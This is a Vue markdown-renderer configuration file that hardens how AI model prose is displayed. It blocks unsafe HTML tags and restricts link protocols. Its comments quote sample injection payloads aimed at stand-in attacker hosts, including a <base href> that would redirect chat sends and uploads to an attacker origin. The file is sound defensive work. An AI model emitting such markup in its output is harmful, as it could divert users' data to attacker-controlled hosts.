// utils/smConfig.js — shared vue-stream-markdown configuration.
// ONE place owns the security posture for every markdown surface (chat rows,
// preview dock, skill dialogs): model-prose is UNTRUSTED input.
import { h, markRaw } from 'vue';
import ArtifactChip from '../components/ArtifactChip.vue';
import FilePill from '../components/FilePill.vue';
import SmAlertDialog from '../components/SmAlertDialog.vue';

// Raw HTML custom tags that are never safe from model prose render NOTHING.
// Comark parses native tags into the same document model; without a mapping
// they would render as real elements (script/iframe emitted verbatim —
// verified by test). Nulling documents intent and survives library default
// changes.
const NULL_COMPONENT = markRaw({ render: () => null });

// Designed replacements for the library's builtin shadcn-styled UI surfaces.
// Alert = the link-visit confirm ("Open external link?") — swapped for our
// PrimeVue Dialog so every markdown surface renders it in the app's design.
export const smUiComponents = markRaw({
  Alert: markRaw(SmAlertDialog),
});

export const smComponents = markRaw({
  artifact: markRaw(ArtifactChip),
  'file-pill': markRaw(FilePill),
  script: NULL_COMPONENT, iframe: NULL_COMPONENT, object: NULL_COMPONENT,
  embed: NULL_COMPONENT, style: NULL_COMPONENT, form: NULL_COMPONENT,
  button: NULL_COMPONENT,
  // <input> is not blanket-nulled: the library renders GFM task-list
  // checkboxes (`- [x]`) through the SAME `input` mapping, and a blanket
  // null stripped them from every markdown surface (verified by probe).
  // This component renders real checkboxes only; every other model-prose
  // input (type=image remote fetches, form-action phish, color/date probes)
  // renders nothing. on* handlers are already stripped by the security plugin.
  input: markRaw({ render: () => null, props: { type: { type: String, default: 'text' }, checked: { type: Boolean, default: false }, disabled: { type: Boolean, default: true } }, setup: (p) => () => p.type === 'checkbox' ? h('input', { type: 'checkbox', checked: p.checked, disabled: true }) : null }),
  // Model-prose tags the first pass missed — each renders as a REAL element
  // from untrusted output (verified by jsdom mount probes):
  //   link  → `<link rel=stylesheet href=https://evil/x.css>` loads a remote
  //           stylesheet (href allowlist only checks protocol, not intent)
  //   meta  → `<meta http-equiv=refresh>` element, refresh-prone
  //   video/audio → remote media fetches from arbitrary hosts
  //   svg   → inline SVG is an XSS/defacement carrier (filters, foreignObject)
  link: NULL_COMPONENT, meta: NULL_COMPONENT, video: NULL_COMPONENT,
  audio: NULL_COMPONENT, svg: NULL_COMPONENT,
  // base → `<base href="https://evil.com/">` recomputes document.baseURI
  // (even from <body>): every root-relative fetch/EventSource/img in the
  // SPA would resolve against the attacker origin while still SENDING
  // bodies (chat sends, uploads). Protocol validation passes https, so
  // only this map stops it.
  base: NULL_COMPONENT, head: NULL_COMPONENT,
});

// Protocol allowlist (parity with the retired DOMPurify posture: the '*'
// default would pass javascript: URIs). data:image stays allowed — the chat
// renders model-generated data-URI previews.
export const smHardenOptions = markRaw({
  allowedProtocols: ['http', 'https', 'mailto'],
  allowDataImages: true,
});

// Extensions built once (Shiki/KaTeX factory lifecycles are per-instance).
import { code } from '@stream-markdown/code';
import { math } from '@stream-markdown/math';
import { mermaid } from '@stream-markdown/mermaid';

export const smExtensions = markRaw({
  code: code({ theme: ['github-light', 'github-dark'] }),
  math: math(),
  // Mermaid is a FIRST-CLASS extension of the markdown renderer, not something
  // to post-process. The package was already installed but never registered,
  // so every ```mermaid block rendered as a plain code block — in chat and in
  // the file preview. A hand-rolled renderer in PreviewBody tried to upgrade
  // the DOM afterwards, but the library's own output shape never matched its
  // selector, and it imported the @stream-markdown/mermaid PLUGIN (no
  // initialize()) while expecting mermaid.js. Registering the extension is the
  // whole fix: the library renders the diagram as it parses.
  mermaid: mermaid(),
});
